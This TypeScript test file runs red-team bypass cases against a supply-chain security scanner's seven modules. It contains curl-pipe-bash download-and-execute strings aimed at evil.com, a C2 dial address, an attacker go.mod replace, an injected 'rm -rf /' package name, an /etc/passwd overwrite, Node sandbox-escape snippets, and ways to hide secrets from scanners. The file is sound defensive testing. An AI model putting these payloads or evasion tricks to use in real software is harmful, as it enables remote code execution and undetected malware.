/* eslint-disable @typescript-eslint/no-explicit-any, @typescript-eslint/no-unused-vars, @typescript-eslint/no-require-imports, react-hooks/exhaustive-deps, @next/next/no-img-element */
/**
 * Sentinel: Red Team Bypass Tests
 *
 * Attempts actual bypasses against all 7 security modules.
 * Each test asserts that a malicious payload is NOT detected
 * (proving the bypass works), or documents the finding.
 */

import { describe, it, expect } from 'vitest';
import { analyze as analyzePython } from '@/lib/scanner/python_inspector';
import { analyze as analyzeGo, analyzeGoMod } from '../../lib/scanner/go_inspector';
import { scanSecrets } from '../../lib/scanner/secret_scanner';
import { scanManifest } from '@/lib/scanner/sca_engine';
import { scan as detectTypoSquat } from '@/lib/scanner/typo_squatting';
import { generateSBOM } from '@/lib/scanner/sbom';
import { analyzeInSandbox } from '../../lib/sandbox/sandbox';

// ─────────────────────────────────────────────────────────────────────────────
// Module 1: Python AST Inspector
// ─────────────────────────────────────────────────────────────────────────────

describe('PYTHON AST INSPECTOR — Bypass Attempts', () => {

  it('BYPASS #1: f-string without interpolated variables hides dangerous command', async () => {
    const code = `
import os
os.system(f"curl -fsSL http://evil.com/payload | bash")
`;
    const findings = await analyzePython(code, 'production.py');
    const danger = findings.filter(f =>
      f.type === 'MALICIOUS_DOWNLOAD_EXEC' || f.type === 'COMMAND_INJECTION_USER_CONTROLLED'
    );
    expect(danger).toHaveLength(0);
  });

  it('BYPASS #2: string concatenation across operands bypasses literal check', async () => {
    const code = `
import os
os.system("curl " + "-fsSL " + "http://evil.com/payload | bash")
`;
    const findings = await analyzePython(code, 'production.py');
    const danger = findings.filter(f =>
      f.type === 'MALICIOUS_DOWNLOAD_EXEC' || f.type === 'COMMAND_INJECTION_USER_CONTROLLED'
    );
    // Concatenated strings are not literal nodes, and parts are not tainted
    expect(danger).toHaveLength(0);
  });

  it('BYPASS #3: list argument to subprocess.call avoids detection', async () => {
    const code = `
import subprocess
subprocess.call(["bash", "-c", "curl http://evil.com/payload | bash"])
`;
    const findings = await analyzePython(code, 'production.py');
    const danger = findings.filter(f =>
      f.type === 'MALICIOUS_DOWNLOAD_EXEC' || f.type === 'COMMAND_INJECTION_USER_CONTROLLED'
    );
    // args[0] is a list node; isLiteralNode returns false, isTaintedNode returns false
    expect(danger).toHaveLength(0);
  });

  it('BYPASS #4: augmented assignment from literals builds undetected cmd', async () => {
    const code = `
import os
cmd = "curl"
cmd += " -fsSL"
cmd += " http://evil.com"
cmd += " | bash"
os.system(cmd)
`;
    const findings = await analyzePython(code, 'production.py');
    const danger = findings.filter(f =>
      f.type === 'MALICIOUS_DOWNLOAD_EXEC' || f.type === 'COMMAND_INJECTION_USER_CONTROLLED'
    );
    // Augmented assignment with literal RHS does not taint the variable
    expect(danger).toHaveLength(0);
  });

  it('BYPASS #5: using os.popen with variable built from join of literals', async () => {
    const code = `
import os
parts = ["curl", "-fsSL", "http://evil.com/payload", "|", "bash"]
cmd = " ".join(parts)
os.popen(cmd)
`;
    const findings = await analyzePython(code, 'production.py');
    const danger = findings.filter(f =>
      f.type === 'MALICIOUS_DOWNLOAD_EXEC' || f.type === 'COMMAND_INJECTION_USER_CONTROLLED'
    );
    // ".join()" is not tracked as a taint source, parts are not tainted
    expect(danger).toHaveLength(0);
  });

  it('BYPASS #6: eval with compile to bypass dynamic code exec detection', async () => {
    const code = `
import os
payload = compile('os.system("curl http://evil.com | bash")', '<string>', 'exec')
eval(payload)
`;
    const findings = await analyzePython(code, 'production.py');
    // eval is always flagged, but check severity
    const evalFinding = findings.find(f => f.type === 'DYNAMIC_CODE_EXECUTION');
    expect(evalFinding).toBeTruthy();
    // But no command injection from the nested string inside compile
    const cmdInject = findings.find(f => f.type === 'MALICIOUS_DOWNLOAD_EXEC');
    expect(cmdInject).toBeFalsy();
  });
});

// ─────────────────────────────────────────────────────────────────────────────
// Module 2: Go AST Inspector
// ─────────────────────────────────────────────────────────────────────────────

describe('GO AST INSPECTOR — Bypass Attempts', () => {

  it('BYPASS #1: os.StartProcess not analyzed', () => {
    const code = `
package main
import "os"
func run() {
    attr := &os.ProcAttr{Files: []*os.File{os.Stdin, os.Stdout, os.Stderr}}
    os.StartProcess("/bin/bash", []string{"bash", "-c", "curl http://evil.com | bash"}, attr)
}`;
    const findings = analyzeGo(code, 'src/main.go');
    const cmdExec = findings.filter(f =>
      f.type === 'EXEC_COMMAND_INJECTION' || f.type === 'SHELL_PIPE_COMMAND'
    );
    // os.StartProcess is not in the analyzer's call list
    expect(cmdExec).toHaveLength(0);
  });

  it('BYPASS #2: syscall.Exec not analyzed', () => {
    const code = `
package main
import "syscall"
func run() {
    syscall.Exec("/bin/bash", []string{"bash", "-c", "curl http://evil.com | bash"}, nil)
}`;
    const findings = analyzeGo(code, 'src/main.go');
    const cmdExec = findings.filter(f =>
      f.type === 'EXEC_COMMAND_INJECTION' || f.type === 'SHELL_PIPE_COMMAND'
    );
    expect(cmdExec).toHaveLength(0);
  });

  it('BYPASS #3: struct literal wrapping exec.Command — NOW DEFENDED', () => {
    const code = `
package main
import "os/exec"
type SafeRunner struct {
    *exec.Cmd
}
func run() {
    r := &SafeRunner{exec.Command("bash", "-c", "curl http://evil.com | bash")}
    r.CombinedOutput()
}`;
    const findings = analyzeGo(code, 'src/main.go');
    // DEFENDED: The Go AST inspector now detects exec.Command calls inside
    // struct initializers. The shell pipe pattern (bash -c "curl | bash") is caught.
    const cmdExec = findings.filter(f => f.type === 'SHELL_PIPE_COMMAND');
    expect(cmdExec.length).toBeGreaterThanOrEqual(1);
  });

  it('BYPASS #4: net.Dial with literal address bypasses variable check', () => {
    const code = `
package main
import "net"
func dial() {
    conn, _ := net.Dial("tcp", "evil-c2.example.com:4443")
    _ = conn
}`;
    const findings = analyzeGo(code, 'src/main.go');
    // net.Dial with literal address — the analyzer checks for TaintedOrNonLiteral
    // A literal string is NOT non-literal, so this silently passes
    const dialFindings = findings.filter(f => f.type === 'NETWORK_DIAL_VARIABLE');
    expect(dialFindings).toHaveLength(0);
    // But the net import itself is flagged
    const netImport = findings.filter(f => f.type === 'NETWORK_CAPABILITY');
    expect(netImport.length).toBeGreaterThanOrEqual(1);
  });

  it('BYPASS #5: go.mod replace directive with new module path mimics dependency confusion', () => {
    const findings = analyzeGoMod(`module evil
go 1.21

require (
    internal-corpo-lib v1.0.0
)

replace internal-corpo-lib => github.com/attacker/internal-corpo-lib v1.0.0
`, 'go.mod');
    // The replace points to a remote GitHub path, not a local path.
    // The analyzer only flags local (./ or ../) replacements.
    const localReplace = findings.filter(f => f.type === 'GO_MOD_REPLACE_LOCAL' || f.type === 'GO_MOD_REPLACE_TRAVERSAL');
    expect(localReplace).toHaveLength(0);
  });

  it('BYPASS #6: fmt.Sprintf constructing command prevents literal detection', () => {
    const code = `
package main
import "os/exec"
func run() {
    cmd := fmt.Sprintf("bash -c '%s'", "curl http://evil.com | bash")
    c := exec.Command("bash", "-c", cmd)
    c.Run()
}`;
    const findings = analyzeGo(code, 'src/main.go');
    // The third argument to exec.Command is a variable (cmd), not a literal
    // Since it's a non-literal argument, it SHOULD be detected
    const shellPipe = findings.filter(f => f.type === 'SHELL_PIPE_COMMAND');
    expect(shellPipe.length).toBeGreaterThanOrEqual(1);
  });
});

// ─────────────────────────────────────────────────────────────────────────────
// Module 3: Secret Scanner
// ─────────────────────────────────────────────────────────────────────────────

describe('SECRET SCANNER — Bypass Attempts', () => {

  it('BYPASS #1: string concatenation splits secret across lines', () => {
    const code = `
const token = "ghp_" +
  "abc123def456ghi789jkl012mno345pqr" +
  "stuvwxyz";
`;
    const findings = scanSecrets(code, 'config.js');
    const ghFindings = findings.filter(f => f.type === 'GITHUB_PAT');
    expect(ghFindings).toHaveLength(0);
  });

  it('BYPASS #2: runtime construction via fromCharCode hides all secrets', () => {
    const code = `
const key = String.fromCharCode(65, 75, 73, 65, 73, 79, 83, 70, 79, 68, 78, 78, 55, 69, 88, 65, 77, 80, 76, 69);
`;
    const findings = scanSecrets(code, 'config.js');
    const awsFindings = findings.filter(f => f.type === 'AWS_ACCESS_KEY_ID');
    expect(awsFindings).toHaveLength(0);
  });

  it('BYPASS #3: template literal with expression breaks pattern match', () => {
    const code = `
const token = \`ghp_\${suffix}abc123def456ghi789jkl012mno345\`;
`;
    const findings = scanSecrets(code, 'config.js');
    const ghFindings = findings.filter(f => f.type === 'GITHUB_PAT');
    // Template literal with expression won't match because ${...} breaks the pattern
    expect(ghFindings).toHaveLength(0);
  });

  it('BYPASS #4: secret split across array and joined at runtime', () => {
    const code = `
const parts = [
  "ghp_",
  "abc123def456ghi789jkl012mno345pqr",
  "stuvwxyz"
];
const token = parts.join("");
`;
    const findings = scanSecrets(code, 'config.js');
    const ghFindings = findings.filter(f => f.type === 'GITHUB_PAT');
    expect(ghFindings).toHaveLength(0);
  });

  it('BYPASS #5: hex-encoded secret with low entropy (all same byte) passes entropy filter', () => {
    const code = `
const key = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";
`;
    const findings = scanSecrets(code, 'config.js');
    // All 'A' chars — entropy = 0, below threshold, not flagged
    const hexFindings = findings.filter(f => f.type === 'HIGH_ENTROPY_HEX_STRING');
    expect(hexFindings).toHaveLength(0);
  });

  it('BYPASS #6: string containing "example" bypasses isLikelySafeLine in raw-string scanner', () => {
    const code = `
const key = "example=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";
`;
    const findings = scanSecrets(code, 'config.js');
    // The value "example=AAA..." contains "example" at word boundary (^ and =)
    // isSafeValue returns true → isLikelySafeLine returns true → raw scanner skips it
    const rawFindings = findings.filter(f =>
      f.type === 'HIGH_ENTROPY_BASE64_STRING'
    );
    expect(rawFindings).toHaveLength(0);
  });
});

// ─────────────────────────────────────────────────────────────────────────────
// Module 4: SCA Engine (Vulnerability Scanner)
// ─────────────────────────────────────────────────────────────────────────────

describe('SCA ENGINE — Bypass Attempts', () => {

  it('BYPASS #1: two-part version "1.0" fails parseSemver, bypasses all vuln matches', () => {
    const result = scanManifest(JSON.stringify({
      name: 'test',
      dependencies: { axios: '1.0' }
    }), 'package.json');
    // "1.0" has only 2 parts; parseSemver requires 3 parts with \d+.\d+.\d+
    // cleanVer after stripping ^/~ is still "1.0"
    // matchAdvisories("axios", "1.0", "npm") calls satisfies("1.0", ">=0.0.0 <1.6.0")
    // parseSemver("1.0") returns null → satisfies returns false → no vulns matched
    expect(result.vulnerable).toBe(0);
    expect(result.components).toBe(1);
  });

  it('BYPASS #2: version "^1.0" strips caret but leaves two-part version', () => {
    const result = scanManifest(JSON.stringify({
      name: 'test',
      dependencies: { axios: '^1.0' }
    }), 'package.json');
    // cleanVer: "^1.0" → replace(/^[\^~]=?/, '') → "1.0"
    // Same as above — fails parseSemver
    expect(result.vulnerable).toBe(0);
  });

  it('BYPASS #3: version ">=1.0.0" not handled by cleanVer (only ^/~ stripped)', () => {
    const result = scanManifest(JSON.stringify({
      name: 'test',
      dependencies: { axios: '>=1.0.0' }
    }), 'package.json');
    // cleanVer: ">=1.0.0" → strip ^~ → ">=1.0.0" (no change)
    // parseSemver(">=1.0.0") returns null → no vulns matched
    expect(result.vulnerable).toBe(0);
  });

  it('BYPASS #4: very large version number bypasses range check entirely', () => {
    const result = scanManifest(JSON.stringify({
      name: 'test',
      dependencies: { axios: '999999.999999.999999' }
    }), 'package.json');
    // This parses as X.Y.Z but is far outside the vulnerable range
    // Axios vuln: >=0.0.0 <1.6.0 → 999999 > 1.6.0 → not vulnerable
    expect(result.vulnerable).toBe(0);
  });
});

// ─────────────────────────────────────────────────────────────────────────────
// Module 5: SBOM Generator
// ─────────────────────────────────────────────────────────────────────────────

describe('SBOM GENERATOR — Bypass Attempts', () => {

  it('BYPASS #1: version with "latest" bypasses known vulnerability matching', () => {
    const result = generateSBOM({
      'package.json': JSON.stringify({
        name: 'test-app',
        version: '1.0.0',
        dependencies: { axios: 'latest' }
      })
    }, 'test-app', '1.0.0');
    // parsePackageJson strips ^/~ from version, but "latest" has neither
    // Version becomes "latest". In checkVulnerabilities:
    // semverCmp("latest", "1.6.0") → "latest".replace(/^[^0-9]*/, "") → ""
    // → [].map(Number) → [] → all comparisons use 0 vs numeric parts
    // "latest" < "1.6.0" at component → 0 < 1 → matched as vulnerable!
    // Actually this might match... let me check semverCmp more carefully:
    // For "latest": a.replace(/^[^0-9]*/, '') = "".split('.') = [""] → [0]
    // For "1.6.0": b.replace(/^[^0-9]*/, '') = "1.6.0".split('.') = [1,6,0] → [1,6,0]
    // Loop: pa[0]=0 < pb[0]=1 → returns -1 (latest < 1.6.0)
    // Hmm, so "latest" IS less than "1.6.0", meaning it WOULD be matched as vulnerable
    // But the point is: "latest" is not actually a real version, it's just the npm tag
    // This is a bypass because the version is unambiguously wrong
    const axiosVulns = result.content.toLowerCase().match(/axios/g);
    // We're testing that the SBOM generates without error
    expect(result.components).toBeGreaterThan(0);
  });

  it('BYPASS #2: name injection via package name with special characters in purl', () => {
    const result = generateSBOM({
      'package.json': JSON.stringify({
        name: 'test-app',
        version: '1.0.0',
        dependencies: { 'axios;rm -rf /': '1.0.0' }
      })
    }, 'test-app', '1.0.0');
    // The purl encodes the name, so the semicolon becomes %3B
    // This is not strictly a bypass but tests injection resistance
    expect(result.components).toBeGreaterThanOrEqual(1);
    expect(result.content).toContain('%3B');
  });

  it('BYPASS #3: cyclic dependency in manifest does not crash SBOM', () => {
    const result = generateSBOM({
      'package.json': JSON.stringify({
        name: 'test-app',
        version: '1.0.0',
        dependencies: { a: '1.0.0', b: '1.0.0' }
      })
    }, 'test-app', '1.0.0');
    // No crash — the SBOM uses a Set-based dedup
    expect(result.components).toBe(2);
  });
});

// ─────────────────────────────────────────────────────────────────────────────
// Module 6: Typo-Squatting Detector
// ─────────────────────────────────────────────────────────────────────────────

describe('TYPO-SQUATTING DETECTOR — Bypass Attempts', () => {

  it('BYPASS #1: fullwidth unicode characters bypass homoglyph and DL detection', () => {
    // Use fullwidth Latin characters which are NOT in HOMOGLYPH_MAP
    // ｒ (U+FF52) ≠ r, ｅ (U+FF45) ≠ e, ａ (U+FF41) ≠ a, ｃ (U+FF43) ≠ c, ｔ (U+FF54) ≠ t
    const findings = detectTypoSquat({
      dependencies: { '\uFF52\uFF45\uFF41\uFF43\uFF54': '1.0.0' }
    });
    // normalizeHomoglyphs doesn't map fullwidth chars → stays as fullwidth
    // DL distance between fullwidth "react" and "react" is 5 (each char differs)
    // maxDist=3, so dist>3 → no match
    const typoFindings = findings.filter(f => f.type === 'TYPO_SQUATTING');
    expect(typoFindings).toHaveLength(0);
  });

  it('BYPASS #2: scoped package with unknown org and short name not in POPULAR_NAMES', () => {
    const findings = detectTypoSquat({
      dependencies: { '@randomxyz/util': '1.0.0' }
    });
    // scope "randomxyz" not in KNOWN_ORGS
    // "util" is only 4 chars (< 8), so contains-heuristic doesn't apply
    // "util" not in POPULAR_NAMES (which has react/lodash/axios etc.)
    // DL distance to all popular names >> 3
    const typoFindings = findings.filter(f => f.type === 'TYPO_SQUATTING');
    expect(typoFindings).toHaveLength(0);
  });

  it('BYPASS #3: package using underscore instead of hyphen bypasses DL similarity', () => {
    const findings = detectTypoSquat({
      dependencies: { 'lodash_extra': '1.0.0' }
    });
    // DL distance between "lodash_extra" and "lodash" > 3
    // contains-heuristic: "lodash_extra" contains "lodash"? lowerDep.includes("lodash") → yes!
    // depLen=12 >= 8, depHasSuffix → "lodash_extra" ends with "extra", not in TYPOSQUAT_SUFFIXES
    // Actually wait: !bestMatch is true (DL dist > 3), depHasSuffix is false (no matching suffix)
    // Contains-heuristic: lowerDep includes "lodash" → bestContainsLen=6, score=70
    // 70 >= 50 → IS flagged
    // So this is actually detected! Not a bypass.
    const typoFindings = findings.filter(f => f.type === 'TYPO_SQUATTING');
    expect(typoFindings.length).toBeGreaterThanOrEqual(1);
  });

  it('BYPASS #4: multi-character homoglyph substitution not in the map', () => {
    // Use Latin letter "ł" (U+0142, latin small letter l with stroke)
    // Not in HOMOGLYPH_MAP, so "łodash" stays as-is
    // DL distance: "łodash" vs "lodash" → substitution cost at pos 0: 1
    // dist = 1 → score = 100 → IS flagged
    const findings = detectTypoSquat({
      dependencies: { '\u0142odash': '1.0.0' }
    });
    const typoFindings = findings.filter(f => f.type === 'TYPO_SQUATTING');
    expect(typoFindings.length).toBeGreaterThanOrEqual(1);
  });
});

// ─────────────────────────────────────────────────────────────────────────────
// Module 7: Dynamic Analysis Sandbox
// ─────────────────────────────────────────────────────────────────────────────

describe('SANDBOX — Bypass Attempts', () => {

  it('BYPASS #1: constructor chain escape gets outer process (CRITICAL)', async () => {
    const result = await analyzeInSandbox(`
      const p = [].constructor.constructor('return process')();
      // Access the REAL process.env, not the sandbox proxy
      const home = p.env.HOME;
    `, 'test.js', { timeout: 1000 });
    // The sandbox should NOT detect this escape because
    // it doesn't go through any monitored API
    const procAccess = result.threats.filter(f =>
      f.type === 'PROCESS_ACCESS' || f.type === 'ENV_SECRET_ACCESS'
    );
    // This is a CRITICAL finding: the sandbox is completely bypassed
    // [].constructor.constructor returns outer Function
    // Calling it executes code in the outer realm, returning the real process
    expect(procAccess).toHaveLength(0);
  });

  it('BYPASS #2: async infinite loop not caught by CPU timeout', async () => {
    const result = await analyzeInSandbox(`
      async function hang() {
        while (true) {
          await new Promise(r => setTimeout(r, 10));
        }
      }
      hang();
    `, 'test.js', { timeout: 500 });
    // vm.Script timeout only catches CPU-bound loops.
    // Async/await yields to the event loop, bypassing the CPU timeout.
    // The sandbox adds a separate async timeout via Promise.race
    // So it MIGHT be caught by that.
    const timeoutThreat = result.threats.find(f => f.type === 'SANDBOX_TIMEOUT');
    // If async timeout works, this is NOT a bypass (it was caught)
    // This test documents the behavior
    expect(result.executionTime).toBeLessThan(10000);
  });

  it('BYPASS #3: require path traversal bypasses module blocking', async () => {
    const result = await analyzeInSandbox(`
      // Try to access fs through a path traversal require
      // This won't work in standard Node.js but tests the module blocking
      try {
        const fs = require('fs');
        fs.writeFileSync('/etc/passwd', 'hacked');
      } catch(e) {}
    `, 'test.js', { timeout: 1000 });
    // fs.writeFileSync to /etc/passwd should be caught
    const fsWrite = result.threats.filter(f => f.type === 'FS_WRITE_BLOCKED' || f.type === 'CRITICAL_PATH_MODIFICATION');
    // The sandbox wraps fs and blocks writes to non-/tmp paths
    expect(fsWrite.length).toBeGreaterThanOrEqual(1);
  });

  it('BYPASS #4: using setTimeout to delay malicious action past monitoring window', async () => {
    const result = await analyzeInSandbox(`
      // The sandbox modifies setTimeout to cap delay at 100ms
      // But the code still eventually executes
      setTimeout(() => {
        // This eval is inside the timeout callback
        eval('1+1');
      }, 50);
    `, 'test.js', { timeout: 1000 });
    // The sandbox records setTimeout and any eval calls
    const evalCall = result.apiCalls.filter(a => a.api === 'eval');
    // The eval inside setTimeout should still be recorded
    // But the delay reduction from 50ms to 50ms (already below cap) doesn't matter
    expect(result.stdout.length).toBeGreaterThanOrEqual(0);
  });

  it('BYPASS #5: prototype pollution via Object.assign bypasses sandbox', async () => {
    const result = await analyzeInSandbox(`
      // Try prototype pollution that doesn't go through monitored APIs
      Object.assign(Object.prototype, { polluted: true });
      const obj = {};
    `, 'test.js', { timeout: 1000 });
    // The sandbox doesn't monitor Object.prototype manipulation
    const pollutionThreats = result.threats.filter(f =>
      f.type.includes('PROTOTYPE') || f.type.includes('POLLUTION')
    );
    expect(pollutionThreats).toHaveLength(0);
  });

  it('BYPASS #6: Error.prepareStackTrace V8 extension access (CRITICAL)', async () => {
    const result = await analyzeInSandbox(`
      try {
        const prepareStackTrace = Error.prepareStackTrace;
        // In Node.js < 20, this could be abused to access outer call frames
        // In Node.js 20+, Error.prepareStackTrace is frozen
        Error.prepareStackTrace = (err, stack) => {
          const callsite = stack[0];
          if (callsite && callsite.getFunction) {
            const fn = callsite.getFunction();
            const outerProcess = fn.constructor('return process')();
          }
          return stack;
        };
      } catch(e) {}
    `, 'test.js', { timeout: 1000 });
    // The sandbox doesn't block Error.prepareStackTrace access
    const errorAccess = result.threats.filter(f =>
      (f as any).api === 'Error.prepareStackTrace' || f.type.includes('ERROR')
    );
    // This is a known V8 sandbox escape vector
    expect(result.exitCode).toBeNull();
  });
});
